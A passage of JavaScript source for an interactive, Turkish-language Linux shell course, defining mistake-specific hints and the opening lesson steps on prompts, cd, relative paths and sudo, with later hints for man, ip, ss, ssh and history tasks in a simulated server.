    if (c.err.includes('No such file')) return /~/.test(l) ? '~ burada senin home dizinin. Shell onu sudo çalışmadan önce açar.' : /[A-Z]/.test(l) ? 'Linux büyük ve küçük harfi ayırır. Yol /root/not.txt.' : 'Dosyanın tam yolunu yaz: /root/not.txt';
    if (c.err.includes('Is a directory')) return 'Bu bir dizin. Yolun sonuna dosyanın adını ekle.';
  };
  // ls görevlerinde yapılan hataya göre ipucu. dir: listelenmesi istenen dizin
  const listed = (c, dir) => c.ran.some(x => x.name === 'ls' && !x.err && !x.args.includes('--help') && !/^-\w*d/.test(x.args[0] || '') && (p => (p.length ? p : ['.']).some(a => c.shell.abs(a) === dir))(x.args.filter(a => a[0] !== '-')));
  const lsHint = c => {
    const l = c.line.trim();
    if (/^ls-/.test(l)) return 'ls ile seçeneğin arasına boşluk koy.';
    if (/^ls[/~.]/.test(l)) return 'ls ile yolun arasına boşluk koy.';
    if (/^L[Ss]\b/.test(l)) return 'Linux büyük ve küçük harfi ayırır. Komutun adı küçük harfle ls.';
    if (/^(1s|is|sl|s|l)\b/.test(l)) return 'Çok yakın. Komut "list" kelimesinden gelir: önce l, sonra s.';
    if (/^(ll|la|dir)\b/.test(l)) return 'Bazı sistemlerde bu da çalışır. Her Linux\'ta bulunan komut ise ls.';
    if (c.arg('ls', '--help')) return 'Yardımı açtın. Seçeneklere birazdan geleceğiz, şimdi listeyi iste.';
    if (/^pwd\b/.test(l)) return 'pwd yalnızca dizinin adını yazar, içindekileri göstermez.';
    if (/^cat\b/.test(l)) return 'cat bir dosyanın içini gösterir. Dizindeki adları listeleyen komut başka.';
    if (c.err.includes('No such file')) return 'Böyle bir dosya ya da dizin yok. Yazımı kontrol et.';
  };
  // Gizli dosya görevinde yapılan hataya göre ipucu
  const allFlag = a => /^-\w*[aA]/.test(a) || a === '--all' || a === '--almost-all';
  const hiddenHint = c => {
    const l = c.line.trim(), ls = c.ran.filter(x => x.name === 'ls').pop();
    if (/^ls\s+[−–—]/.test(l)) return 'Bu, eksi işareti değil uzun çizgi. Klavyedeki - tuşunu kullan.';
    if (/^ls\s+-\s+\w/.test(l)) return 'Tire ile harf arasında boşluk olmaz.';
    if (/^ls\s+[aA]$/.test(l)) return 'Tiresiz yazınca ls bunu dosya adı sandı. Seçenek - ile başlar.';
    if (/^ls\s+--[aA]$/.test(l)) return 'Tek harfli seçenek tek tire alır, uzun adı iki tire.';
    if (c.arg('ls', '--help')) return 'Doğru yerdesin. "starting with ." geçen satırı bul ve o seçenekle ls çalıştır.';
    if (c.used('man') && !c.err) return 'Kılavuz açık. / yazıp "starting" kelimesini ara, bulduğun seçeneği q ile çıkınca dene.';
    if (ls && !ls.err && ls.args.some(allFlag)) return c.shows('.bashrc') ? 'Seçenek doğru ama bu listede yalnızca bir kısmı var. Seçeneği tek başına dene.' : `Seçenek doğru ama başka bir dizini listeledin. Home dizini için ${c.shell.cwd === c.shell.vars.HOME ? 'yol yazma' : 'önce cd yaz'}.`;
    if (/^(ls|echo)\b.*\s\.\w*\*?/.test(l) && c.out.includes('.bash')) return 'Bu adlar göründü çünkü onları kendin verdin. Aranan, ls\'e hepsini göstermesini söyleyen seçenek.';
    if (/^cat\b/.test(l)) return 'cat bir dosyanın içini gösterir. Burada adları listeletiyorsun.';
    if (/^ls\s+--?\w/.test(l) && c.err) return 'Böyle bir seçenek burada yok. Tahmin etmek yerine ls --help çıktısına bak.';
    if (ls && !ls.err) return 'Listede nokta ile başlayan dosya yok. Bunun için bir seçenek var.';
    return lsHint(c);
  };
  // Boyuta göre sıralama görevi: istenen yönde ve home dizininde mi
  const lastLs = c => c.ran.filter(x => x.name === 'ls').pop() || { args: [] };
  const sortedBy = a => (a.map(x => x === '--sort=size' ? '-S' : x === '--sort=time' ? '-t' : x).filter(x => /^-\w/.test(x)).join('').match(/[St]/g) || []).pop();
  const reversed = a => a.some(x => /^-\w*r/.test(x) || /^--rev/.test(x));
  const bySize = (c, rev) => { const x = lastLs(c); return c.shows('yedek.tar') && listed(c, c.shell.vars.HOME) && sortedBy(x.args) === 'S' && reversed(x.args) === rev; };
  const sizeHint = (c, rev) => {
    const l = c.line.trim(), x = lastLs(c), by = sortedBy(x.args);
    if (/^ls\s+[−–—]/.test(l)) return 'Bu, eksi işareti değil uzun çizgi. Klavyedeki - tuşunu kullan.';
    if (/^ls\s+-\s+\w/.test(l)) return 'Tire ile harf arasında boşluk olmaz.';
    if (/^ls\s+(-l\s+)?[sS]$/.test(l)) return 'Tiresiz yazınca ls bunu dosya adı sandı. Seçenek - ile başlar.';
    if (c.arg('ls', '--help')) return `Doğru yerdesin. "${rev && !/size/.test(l) ? 'size" ve "reverse' : 'size'}" geçen satıra bak.`;
    if (c.used('man') && !c.err) return 'Kılavuz açık. / yazıp "size" kelimesini ara, bulduğun seçeneği q ile çıkınca dene.';
    if (/^ls\s+--sort(\s|$)/.test(l)) return 'Uzun seçenekte değer = ile bitişik yazılır, arada boşluk olmaz.';
    if (/^ls\s+--(size|sort=)/.test(l) && c.err) return 'Uzun adı tahmin etme. ls --help çıktısında "size" geçen satırlara bak.';
    if (/^ls\s.*-\w*s/.test(l)) return 'Küçük s farklı bir seçenek. Yardım çıktısındaki harfe dikkat et.';
    if (/\|\s*sort\b/.test(l)) return 'sort satırları metin olarak sıralar, boyuta bakmaz. ls kendi içinde boyuta göre sıralayabilir.';
    if (/^(du|df)\b/.test(l)) return 'Bu komut disk kullanımı içindir. Burada ls\'in bir seçeneği yeterli.';
    if (by === 'S' && !x.err && !listed(c, c.shell.vars.HOME)) return `Seçenek doğru ama başka bir dizini listeledin. Home dizini için ${c.shell.cwd === c.shell.vars.HOME ? 'yol yazma' : 'önce cd yaz'}.`;
    if (by === 'S' && !x.err && reversed(x.args) !== rev) return rev ? 'Boyuta göre sıraladın ama en büyük başta. Sırayı ters çevir.' : '-r sırayı ters çeviriyor, bu yüzden en büyük sona kaldı.';
    if (by === 't') return '-t zamana göre sıralar. Sana boyut gerekiyor.';
    if (reversed(x.args) && !x.err) return 'Sırayı ters çevirdin ama sıralama hâlâ ada göre. Boyut seçeneğini de bul.';
    if (x.args.some(a => /^-\w*h/.test(a)) && !x.err) return '-h yalnızca boyutun yazılışını değiştirir, sıralamaya dokunmaz.';
    if (x.args.some(a => /^-\w*l/.test(a)) && !x.err) return 'Boyutları görüyorsun ama sıralama ada göre.';
    if (c.used('ls') && !c.err) return 'Bu liste ada göre sıralı. Boyuta göre sıralayan seçeneği ls --help ile bul.';
    return lsHint(c);
  };
  // --help görevlerinde yapılan hataya göre ipucu
  const helpHint = (c, cmd) => {
    const l = c.line.trim(), on = new RegExp('^' + cmd + '\\s+(.*)').exec(l), a = on ? on[1] : '';
    if (/[−–—]/.test(l)) return 'Bu, eksi işareti değil uzun çizgi. Klavyedeki - tuşuna iki kez bas.';
    if (l.startsWith(cmd + '-')) return `${cmd} ile seçeneğin arasına boşluk koy.`;
    if (l.split(/\s/)[0] !== cmd && l.split(/\s/)[0].toLowerCase() === cmd) return `Linux büyük ve küçük harfi ayırır. Komutun adı küçük harfle ${cmd}.`;
    if (/^help\b/.test(l)) return `help yalnızca bash'in içindeki yerleşik komutları anlatır. ${cmd} ayrı bir program.`;
    if (c.used('man')) return 'man de olurdu, ama burada kısa yardımı istiyoruz.';
    if (a === '-h') return `${cmd}, -h seçeneğini tanımıyor. Hatanın ikinci satırını oku.`;
    if (/^-help\b/.test(a)) return 'Tek tireyle yazınca her harf ayrı bir seçenek sayılır: -h -e -l -p. Uzun seçenek iki tire ile başlar.';
    if (/^-+\s+-*help/.test(a)) return 'Tireler ile help arasında boşluk olmaz.';
    if (/^help\b/i.test(a)) return 'Tiresiz yazınca bu bir seçenek sayılmaz. Başına iki tire koy.';
    if (/^--help/i.test(a)) return 'Seçenek küçük harfle ve bitişik yazılır.';
    if (/^--?\S/.test(a) && c.err) return 'Hatanın ikinci satırı hangi seçeneği yazman gerektiğini söylüyor.';
    if (c.ran.some(x => x.name !== cmd && ['-h', '--help'].includes(x.args[0]))) return `Bu başka bir komutun yardımı. Aynısını ${cmd} için yap.`;
    if (c.used(cmd) && !c.err) return `${cmd} çalıştı ve işini yaptı. Yardımı görmek için bir seçenek eklemen gerekiyor.`;
  };
  // man görevlerinde yapılan hataya göre ipucu. cmd: kılavuzu istenen komut
  const manHint = (c, cmd) => {
    const l = c.line.trim();
    if (c.arg(cmd, '--help')) return 'Bu kısa yardım. Bu adımda tam kılavuzu aç: man.';
    if (/^man\w+/.test(l)) return 'man ile komutun adı arasına boşluk koy.';
    if (/^man$/.test(l)) return `Hangi sayfayı istediğini yazmadın. Ardından komutun adını ver: ${cmd}.`;
    if (/^man\s+-(?!k)/.test(l)) return 'Komutun adını tire koymadan yaz.';
    if (/^\S+\s+man$/.test(l)) return 'Sıra ters: önce man, sonra kılavuzunu istediğin komut.';
    if (/^(Man|MAN)\b/.test(l) || new RegExp('^man\\s+' + cmd + '$', 'i').test(l) && !new RegExp(cmd + '$').test(l)) return 'Linux büyük ve küçük harfi ayırır. Hepsini küçük harfle yaz.';
    if (/^(men|mna|nam|manual|info)\b/.test(l)) return 'Komutun adı man, "manual" kelimesinin kısaltması.';
    if (/^help\b/.test(l)) return 'help yalnızca bash\'in kendi komutlarını anlatır. Diğerleri için man kullan.';
    if (/^man\s+[2-8]\s/.test(l)) return 'Rakam kılavuzun bölümünü seçer. Bu adımda rakam yazmana gerek yok.';
    if (c.used('man')) return `Bu adımda ${cmd} komutunun kılavuzunu aç.`;
    if (new RegExp('^' + cmd + '\\b').test(l)) return `Komutu çalıştırdın. Kılavuzu için başına man yaz.`;
  };
  // Man açıklamalarında arama yapıldı mı: man -f ve düz man sayılmaz
  const searched = c => c.ran.some(x => x.name === 'apropos' || (x.name === 'man' && ['-k', '--apropos'].includes(x.args[0])));
  // apropos görevlerinde yapılan hataya göre ipucu. found: aranan satır, miss: sonuç var ama komut yoksa
  const aproposHint = (c, miss) => {
    const l = c.line.trim(), a = (/^(?:apropos|man\s+(?:-k|--apropos))\s+(.*)/.exec(l) || [])[1];
    if (/^(apropos|man\s+-k)$/.test(l)) return 'Aranacak kelimeyi yazmadın. Komutun ne iş yaptığını anlatan İngilizce bir kelime ver.';
    if (/^(ap+rop\w*|a\s+propos|appropos|apropo)\b/.test(l) && a === undefined) return 'Çok yakın. Komutun yazılışı: apropos.';
    if (/^(Apropos|APROPOS)\b/.test(l)) return 'Linux büyük ve küçük harfi ayırır. Komutun adı küçük harfle apropos.';
    if (c.arg('apropos', '--help')) return 'Bu apropos\'un yardımı. Şimdi aradığın işi anlatan bir kelimeyle çalıştır.';
    if (/^whatis\b|^man\s+-f\b/.test(l)) return 'whatis adını bildiğin komutu açıklar. Burada ad değil, açıklama aranacak.';
    if (/^man\b/.test(l) && a === undefined) return 'man sayfanın adını ister, sen ise adı bilmiyorsun. Açıklamalarda arayan komut apropos.';
    if (/^help\b/.test(l)) return 'help yalnızca bash\'in kendi komutlarını anlatır. Man açıklamalarında arayan komut apropos.';
    if (a === undefined) return 'Adını bilmediğin komutu bulmak için man açıklamalarında ara: apropos ve bir kelime.';
    if (/[çğıöşüÇĞİÖŞÜ]|parola|sifre|kopya|dosya|degis|kullanici|dizin|klas/i.test(a)) return 'Man açıklamaları İngilizce. Aynı kelimenin İngilizcesini dene.';
    if (/^["'].*\s.*["']/.test(a) && c.err) return 'Tırnak içindeki sözler yan yana, aynen aranır. Tek kelimeyle dene.';
    if (/\s-?-?a(nd)?\b|^-a/.test(' ' + a) && c.err) return '-a bütün kelimelerin birlikte geçmesini ister. Tek kelimeyle dene.';
    if (c.err.includes('nothing appropriate')) return 'Bu kelime hiçbir açıklamada geçmiyor. Yazımı kontrol et ya da daha sık kullanılan bir kelime seç.';
    return miss;
  };
  // Man bölümü görevlerinde yapılan hataya göre ipucu
  const sectionHint = (c, name) => {
    const l = c.line.trim(), w = l.split(/\s+/);
    if (/^man\s+\w+\(\d\)/.test(l)) return 'Tırnaksız parantez bash için özel bir işarettir. Bölüm numarasını addan önce yaz.';
    if (new RegExp('^man\\s+' + name + '\\s+\\d$').test(l)) return 'Sıra ters: önce bölüm numarası, sonra ad.';
    if (/^man\s+\d$/.test(l)) return 'Bölümü seçtin ama sayfanın adını yazmadın.';
    if (/^man\s+\d[a-z]/.test(l)) return 'Numara ile ad arasına boşluk koy.';
    if (/^man\s+-\d/.test(l)) return 'Bölüm numarası tiresiz yazılır.';
    if (/^man\s+(\d\s+)?\/etc\//.test(l)) return `Dosyanın yolunu değil, sayfanın adını yaz: ${name}.`;
    if (/^\d\s+man\b/.test(l)) return 'Önce komut gelir: man, sonra numara, sonra ad.';
    if (w[0] === 'man' && w.length > 1 && w[w.length - 1] !== name && w[w.length - 1].toLowerCase() === name) return 'Sayfanın adı küçük harfle yazılır.';
    if (new RegExp('^man\\s+' + name + '$').test(l)) return `Bu, ${name} komutunun sayfası. Sana dosyanın biçimi gerekiyor, bölüm numarasını ekle.`;
    if (new RegExp('^man\\s+(-[sS]\\s*)?[1-9]\\s+' + name + '$').test(l)) return 'Bu numara başka bir bölümün. Tabloda dosya biçimlerinin numarasına bak.';
    if (/^man\s+(-[sS]\s*)?5\s/.test(l)) return `Bölüm doğru ama ad farklı. Sayfanın adı: ${name}.`;
    if (/^(cat|head|tail|less)\b.*passwd/.test(l)) return 'Dosyanın içini gördün. Alanların ne anlama geldiğini man sayfası anlatır.';
    if (/^(whatis|apropos)\b|^man\s+-[kf]\b/.test(l)) return 'Bölümleri gördün. Şimdi dosya biçimini anlatan bölümün numarasıyla sayfayı aç.';
    return manHint(c, name);
  };
  // Ağ adresi istenirken gelen yanlış cevaplar için ipucu
  const ipHint = c => {
    const l = c.line.trim();
    if (/^(ip\s*config|ipconfig)\b/i.test(l)) return 'ipconfig Windows komutudur. Linux\'taki karşılığı anlatımda.';
    if (/^ip(a|addr)\b/.test(l)) return 'Çok yakın. ip ile nesnenin arasına boşluk koy.';
    if (/^(IP|Ip)\b/.test(l)) return 'Linux büyük ve küçük harfi ayırır. Komutu küçük harfle yaz.';
    if (c.used('man') || /--help\b/.test(l) || l === 'ip') return 'Listede adresleri gösteren nesneyi bul ve ip\'den sonra yaz.';
    if (/^(sudo\s+)?ip\s+.*\blo\b/.test(l) || /^ifconfig\s+lo\b/.test(l)) return 'lo makinenin kendisidir, başkası oradan ulaşamaz. Ağ kartının satırına bak.';
    if (/^(sudo\s+)?ip\b.*-6/.test(l)) return 'Bunlar IPv6 adresleri. IPv4 için inet satırı gerekiyor.';
    if (/^(sudo\s+)?ip\s+(-\S+\s+)*l/.test(l)) return 'link ağ kartını ve MAC adresini gösterir, IP adresini değil. Başka bir nesne dene.';
    if (c.used('ip') && c.code === 0) return 'Bu çıktıda IPv4 adresi yok. inet satırını arıyorsun.';
    if (/^cat\s+\/etc\/hosts/.test(l)) return 'hosts dosyası elle yazılmış bir ad listesidir. Kartın gerçek adresini ip gösterir.';
    if (c.used('ss', 'netstat')) return 'ss bağlantıları ve portları gösterir. Adres için ağ arayüzlerine bak.';
  };
  // Dinleyen portlar istenirken gelen yanlış cevaplar; udp: UDP isteniyor mu
  const ssHint = (c, udp) => {
    const l = c.line.trim();
    if (/^SS\b/i.test(l) && !/^ss\b/.test(l)) return 'Linux büyük ve küçük harfi ayırır. Komutu küçük harfle yaz.';
    if (/^(sudo\s+)?(ss|netstat)\s+[a-z]+$/.test(l)) return 'Seçeneklerin önüne tire koy.';
    if (c.used('man') || /--help\b/.test(l)) return 'Seçenekleri gördün. Şimdi gerekenleri tek tirede birleştir.';
    if (/^(sudo\s+)?nmap\b/.test(l)) return 'nmap dışarıdan tarar. Burada makinenin kendi soketlerine içeriden bakıyorsun.';
    if (/invalid option/.test(c.err)) return 'Bu seçenek yok. Tablodaki harflerden seç.';
    if (c.used('lsof')) return 'lsof da gösterir ama burada bütün listeyi ss ile istiyoruz.';
    if (!c.used('ss', 'netstat') || c.code) return;
    const want = udp ? /udp|UNCONN/ : /LISTEN/;
    if (udp && !want.test(c.out)) return /LISTEN/.test(c.out) ? 'Bunlar TCP portları. TCP harfinin yerine UDP\'ninkini yaz.' : 'Burada dinleyen UDP soketi görünmüyor. UDP ve dinleyenler seçeneklerini birlikte kullan.';
    if (!want.test(c.out)) return /UNCONN/.test(c.out) ? 'Bunlar UDP soketleri. Görev TCP\'yi soruyor.' : 'Burada yalnızca kurulmuş bağlantılar var. Dinleyenleri göstermek için bir seçenek ekle.';
    return 'Dinleyenler görünüyor ama portlar adla yazıyor. Numara için bir seçenek ekle.';
  };
  // Portu açan program istenirken gelen yanlış cevaplar
  const sspHint = c => {
    const l = c.line.trim();
    if (c.used('ps')) return 'ps programları listeler ama hangi portu açtıklarını yazmaz. Portlardan başla.';
    if (/^lsof\s+-/.test(l)) return 'lsof doğru yol ama bu process\'ler başka kullanıcıların. Root yetkisi gerekiyor.';
    if (/sudo\s+(-l|su|-i|-s)\b/.test(l)) return 'Yetkin var. Şimdi port listesini bu yetkiyle iste.';
    if (/command not found/.test(c.err) && /^sudo/.test(l)) return 'sudo\'dan sonra komutun tamamını yaz.';
    if (/ss.*-\S*u\S*/.test(l) && !/-\S*t/.test(l)) return '80 bir TCP portu. UDP yerine TCP\'yi iste.';
    if (!c.used('ss', 'netstat') || c.code) return ssHint(c);
    if (!/LISTEN/.test(c.out)) return 'Dinleyen portlar bu çıktıda yok. Dinleyenler seçeneğini ekle.';
    if (!/Process|PID/.test(c.out)) return 'Çıktıda process bilgisi yok. Onu ekleyen seçenek -p.';
    return /sudo/.test(l) || /users:|\d+\//.test(c.out) ? '80 portunun satırı bu çıktıda numarasıyla görünmüyor. Numara seçeneğini ekle.' : 'Program adları görünmüyor, çünkü bu process\'ler başka kullanıcıların. Aynı komutu root yetkisiyle çalıştır.';
  };
  // SSH ile bağlanırken yapılan hataya göre ipucu
  const sshHint = c => {
    const l = c.line.trim(), who = 'svc-web', host = '10.10.20.7';
    if (/^SSH\b/i.test(l) && !/^ssh\b/.test(l)) return 'Linux büyük ve küçük harfi ayırır. Komutu küçük harfle yaz.';
    if (!/^(sudo\s+)?ssh\b/.test(l)) return c.used('ping') ? 'ping yalnızca ulaşılıyor mu diye bakar. Shell açmak için SSH gerekir.' : /@/.test(l) ? 'Kullanıcı ve adres tamam, başına programın adını yaz.' : undefined;
    if (/^ssh\s*$/.test(l)) return 'Nereye bağlanacağını da yaz: kullanıcı@adres.';
    if (/\s@\s?|@\s/.test(l)) return '@ işaretinin iki yanında boşluk olmaz.';
    if (new RegExp('ssh\\s+' + who + '\\s+' + host).test(l)) return 'Kullanıcı ile adresin arasına boşluk değil @ koy.';
    if (l.includes(host + '@')) return 'Sıra ters. Önce kullanıcı, @ işaretinden sonra adres.';
    if (/:\d+\s*$/.test(l)) return 'Port adresin sonuna iki noktayla yazılmaz, -p ile verilir. Burada gerekmiyor.';
    if (/Permission denied/.test(c.err)) return /@/.test(l) ? 'Sunucuya ulaştın ama bu kullanıcı kabul edilmedi. Adı görevdekiyle karşılaştır.' : 'Kullanıcı yazmayınca ssh kendi adını dener. Adresin önüne kullanıcıyı ve @ ekle.';
    if (/timed out|resolve/.test(c.err)) return 'Bu adrese ulaşılamadı. Adresi görevdekiyle karşılaştır.';
    if (/refused/.test(c.err)) return 'Bu portta dinleyen bir şey yok. Bu sunucu varsayılan portu kullanıyor.';
    if (c.code === 0 && c.shell.machineId !== 'depo') return 'Karşıda tek komut çalıştırıp geri döndün. Shell\'de kalmak için adresten sonra komut yazma.';
  };
  // Senaryo sunucusunda kernel sürümü istenirken gelen yanlış cevaplar
  const depoKernelHint = c => {
    if (c.shows('Ubuntu 20.04')) return 'Bu dağıtımın sürümü. Kernel ayrı bir bilgidir.';
    if (c.used('hostname')) return 'Bu makinenin adı. Soru kernel hakkında.';
    if (c.used('uname')) return c.line.trim() === 'uname' ? 'uname tek başına yalnızca kernel adını yazar. Release için bir seçenek ekle.' : 'Bu seçenek başka bir bilgi veriyor. release kelimesinin baş harfini düşün.';
  };
  // Senaryo sunucusunda grup istenirken gelen yanlış cevaplar
  const depoIdHint = c => {
    if (c.used('whoami')) return 'Kullanıcıyı buldun. Gruplar hâlâ eksik.';
    if (/^id\s+-/.test(c.line.trim())) return 'Bu seçenek çıktıyı kısaltıyor. Hepsini görmek için seçeneksiz çalıştır.';
    if (c.used('sudo')) return 'sudo yetkisine sonra bakarsın. Önce kim olduğunu ve gruplarını öğren.';
    if (c.used('grep', 'cat') && c.out) return 'Bu dosyada cevap satırlar arasında dağınık. Kendi kimliğini doğrudan soran bir komut var.';
  };
  // PS1'e değer verirken yapılan hataya göre ipucu
  const ps1Hint = c => {
    const l = c.line.trim();
    if (c.err.includes('unexpected EOF')) return 'Açtığın tırnağı kapatmayı unuttun.';
    if (/^\$PS1\s*=/.test(l)) return 'Değer verirken adın başına $ konmaz. $ yalnızca değeri okurken gerekir.';
    if (/^(export +)?ps1=/i.test(l) && !/PS1=/.test(l)) return 'Değişken adlarında büyük ve küçük harf ayrıdır. Ad PS1 olmalı.';
    if (/PS1\s+=|PS1=\s/.test(l)) return 'Bash atamada eşittirin çevresinde boşluk kabul etmez.';
    if (/^set\s+PS1/.test(l)) return 'Bash\'te değer vermek için set gerekmez. Doğrudan PS1= ile başla.';
    if (/PS1=.*\$\(/.test(l)) return 'Gerçek bash\'te bu yöntem çalışır ama simülasyon desteklemiyor. Kaçış dizisi kullan.';
    if (/PS1=.*\/[tTdA]/.test(l)) return 'Düz bölü (/) yazdın. Kaçış dizileri ters bölü (\\) ile başlar.';
    if (/PS1=[^'"]*\\/.test(l)) return 'Tırnak kullanmadığın için shell \\ işaretini yuttu. Değeri tek tırnak içine al.';
    if (/^(echo +)?['"]?\\\w/.test(l)) return 'Kaçış dizisi tek başına komut değil. PS1 değerinin içine yaz.';
    if (c.used('date')) return 'date bilgiyi bir kez yazar. Her prompt\'ta görünmesi için PS1 değerini değiştir.';
    if (/^(echo +"?\$)?PS1"?$/.test(l)) return 'Bu yalnızca adı ya da değeri kullanır. Değiştirmek için adından sonra = koyup yeni değeri yaz.';
  };
  // Geçmişi okurken yapılan hataya göre ipucu
  const histHint = c => {
    const l = c.line.trim();
    if (/^sudo\s+history/.test(l)) return 'history ayrı bir program değil, bash\'in içinde yerleşik. sudo olmadan yaz.';
    if (c.used('ls')) return c.shows('.bash_history') ? 'Dosyayı buldun: .bash_history. Şimdi içini oku.' : 'Dosya gizli olduğu için ls onu göstermez. Geçmişi gösteren komutu dene.';
    if (/^(~\/|\.\/)?\.bash_history$/.test(l)) return 'Bu bir dosya, komut değil. İçini cat ile oku.';
    if (/(^|[\s/])bash_history/.test(l)) return 'Dosyanın adı nokta ile başlıyor: .bash_history';
    if (/^h[iı]s/i.test(l) && !/^history\b/.test(l)) return 'Komutun tam adı history, bütün harfleri küçük.';
    if (c.arg('history', '-c')) return 'Bu, listeyi temizledi. Eski komutlar dosyada duruyor: cat ~/.bash_history';
    if (/\.bashrc/.test(l)) return 'Bu, ayar dosyası. Komutlar .bash_history dosyasında.';
    if (/\.bash_history/.test(l) && c.err.includes('Simülasyon')) return 'Dosya doğru ama bu komut simülasyonda yok. cat ile oku.';
    if (/\.bash_history|^history/.test(l) && !c.err) return 'Aradığın satır bu çıktıda yok. Listenin tamamına bak.';
  };
  LAB.addChapter({
    no: 2, title: 'Shell Kullanımı', banner: 'images/02-the-shell.jpg',
    lessons: [
      {
        id: 'prompt-description', title: 'Prompt\'u Okumak', kind: 'interactive',
        end: LAB.fig('prompt-son', 1520, 520, { labels: [['Kullanıcı', 'Kim olduğun', 335], ['Hostname', 'Hangi makine', 645], ['Dizin', 'Nerede olduğun', 913], ['Yetki', '$ ya da #', 1165]] }),
        steps: [
          { id: 'pro-parts',
            alt: { question: '"root@yedek:~#" prompt\'unda ~ hangi dizini gösterir?', options: [
              { t: '/home/yedek', why: 'yedek burada kullanıcı değil, makinenin adı.' },
              { t: '/root', ok: true, why: '~ o anki kullanıcının home dizinidir. Kullanıcı root olduğu için /root.' },
              { t: '/', why: 'Kök dizinde olsaydın prompt\'ta ~ yerine / yazardı.' }] },
            teach: '<p><b>Prompt</b>, shell\'in "hazırım" demesidir. Girişte home dizininde başlarsın:</p><pre>ogrenci@atolye:~$\n│       │      ││\n│       │      │└ $ normal, # root\n│       │      └─ dizin, ~ home dizini\n│       └──────── hostname\n└──────────────── kullanıcı</pre>',
            question: '"ayse@web01:/etc$" prompt\'u ne söylüyor?',
            options: [
              { t: 'ayse adlı makinede, web01 kullanıcısıyla, /etc dizininde', why: 'Sıra tersine döndü: @ işaretinden önce kullanıcı, sonra makine gelir.' },
              { t: 'web01 makinesinde, /etc dizininde, normal kullanıcı', ok: true, why: 'Kullanıcı ayse, makine web01, dizin /etc. Sondaki $ root olmadığını söyler.' },
              { t: 'web01 makinesinde, /etc dizininde, root yetkisiyle', why: 'root olsaydı sonda $ yerine # olurdu.' }] },
          { id: 'pro-cd', banner: 'images/cd.jpg',
            alt: { task: 'Bir servis gece çökmüş. Log\'lara bakmak için /var/log dizinine geç.', hint: 'cd ve ardından tam yol.', solution: 'cd /var/log',
            why: 'Prompt artık /var/log gösteriyor. Yol / ile başladığı için nerede olduğundan bağımsız çalışır.',
            check: c => c.shell.cwd === '/var/log',
            wrong: cdHint },
            teach: '<p>Shell\'de her zaman bir dizinin içindesin. <code>cd &lt;dizin&gt;</code> seni başka bir dizine taşır, prompt da yeni yerini gösterir.</p><p><code>/</code> ile başlayan yol <b>tam yoldur</b>: nerede olursan ol aynı yere gider. <code>/</code> ile başlamayan yol <b>görelidir</b>: bulunduğun dizinden aranır.</p><p>Sunucu incelerken önce buna bak: <code>/etc</code> ayarları, <code>/var/log</code> kayıtları tutar.</p>',
            task: 'Bir sunucunun ayar dosyalarını inceleyeceksin. /etc dizinine geç ve prompt\'un nasıl değiştiğine bak.',
            hint: 'cd komutundan sonra gideceğin yolu yaz.', solution: 'cd /etc',
            why: '~ yerine /etc yazıyor. Nerede olduğunu komut çalıştırmadan görebiliyorsun.',
            check: c => c.shell.cwd === '/etc',
            wrong: cdHint },
          { id: 'pro-relative', banner: 'images/relative.jpg', clean: true, setup: ['cd /var'],
            alt: { setup: ['cd /var/log'], task: '/var/log dizinindesin. Göreli yolla bir üst dizine çık.', hint: 'Üst dizinin kısa adı iki noktadır.', solution: 'cd ..',
            why: '.. her dizinde bir üst dizini gösterir. /var/log içinden /var dizinine çıktın.',
            check: c => c.shell.cwd === '/var' && c.ran.some(x => x.name === 'cd' && /^\./.test(x.args[0] || '')),
            wrong: c => c.shell.cwd === '/var' ? 'Doğru yerdesin ama göreli yol kullanmadın. cd log ile geri dön ve iki noktayla dene.' : cdHint(c) },
            teach: '<p>Göreli yol bulunduğun dizinden devam eder. <code>/var</code> içindeyken <code>www</code> yazmak, <code>/var/www</code> demektir.</p><p><code>..</code> bir üst dizindir. <code>cd ..</code> seni bir basamak yukarı çıkarır.</p><p>Aynı göreli yol başka bir dizinde hata verir ya da seni başka bir yere götürür. Bu yüzden önce prompt\'a bak.</p>',
            task: '/var dizinindesin. İçindeki log dizinine, yolun başına / koymadan geç.',
            hint: 'Dizin zaten bulunduğun yerin içinde. Yalnızca adını vermen yeter.', solution: 'cd log',
            why: 'log, bulunduğun /var içinde arandı ve prompt /var/log oldu. Aynı komut home dizininde hata verirdi, cd /var/log ise her yerden çalışır.',
            check: c => c.shell.cwd === '/var/log' && c.shell.s.prev !== '/var/log' && c.ran.some(x => x.name === 'cd' && /^[^/~-]/.test(x.args[0] || '')),
            wrong: c => c.shell.cwd === '/var/log' ? 'Doğru yerdesin ama tam yol kullandın. cd .. ile çık ve bu kez / olmadan dene.' : c.arg('cd', '/log') ? '/ ile başladığı için log kök dizinde arandı. Baştaki / olmadan dene.' :
              c.used('cd') && c.shell.cwd !== '/var' ? `Şu an ${c.shell.cwd} dizinindesin. ${c.shell.cwd === '/var/www' ? 'cd ..' : 'cd /var'} ile geri dön.` : c.err ? cdHint(c) : undefined },
          { id: 'pro-root', banner: 'images/root.jpg',
            alt: { question: 'Tek bir komutu root olarak çalıştırman gerekiyor. Neden "sudo -i" yerine "sudo <komut>" yazarsın?', options: [
              { t: 'sudo -i yalnızca root kullanıcısında çalışır', why: 'Tam tersi: root olmayan ama sudo yetkisi olan kullanıcı içindir.' },
              { t: 'Yetki o komutla sınırlı kalır', ok: true, why: 'Komut bitince yine normal kullanıcısın. Açık unutulan root shell\'de yanlış bir komut çok daha pahalıya patlar.' },
              { t: 'sudo <komut> daha hızlı çalışır', why: 'Konu hız değil, root yetkisinin ne kadar süre açık kaldığı.' }] },
            teach: '<p><b>root</b> sistemin tam yetkili kullanıcısıdır. Sistem ayarını değiştirmek, hesap açmak, servis yönetmek gibi işler root yetkisi ister.</p><p><code>sudo &lt;komut&gt;</code> tek bir komutu root olarak çalıştırır. <code>sudo -i</code> ise root shell açar: çıkana kadar her komut root olarak çalışır.</p><p>Gerçek sistemde sudo genellikle root\'un değil, senin parolanı sorar. Burada sormuyor.</p>',
            task: 'Sunucuda root yetkisiyle birkaç ayar yapacaksın. root shell aç ve prompt\'ta nelerin değiştiğine bak.',
            hint: 'sudo komutuna tek harflik bir seçenek ver. Komut yazmana gerek yok.', solution: 'sudo -i',
            why: 'Kullanıcı root oldu, $ yerine # geldi. sudo -i seni root\'un home dizinine de götürür, yani ~ artık /root demek. # gördüğünde yavaşla: yanlış bir komut bütün sistemi etkiler.',
            check: c => c.shell.user === 'root',
            wrong: c => {
              const l = c.line.trim();
              if (/^sudo-/.test(l)) return 'sudo ile seçeneğin arasına boşluk koy.';
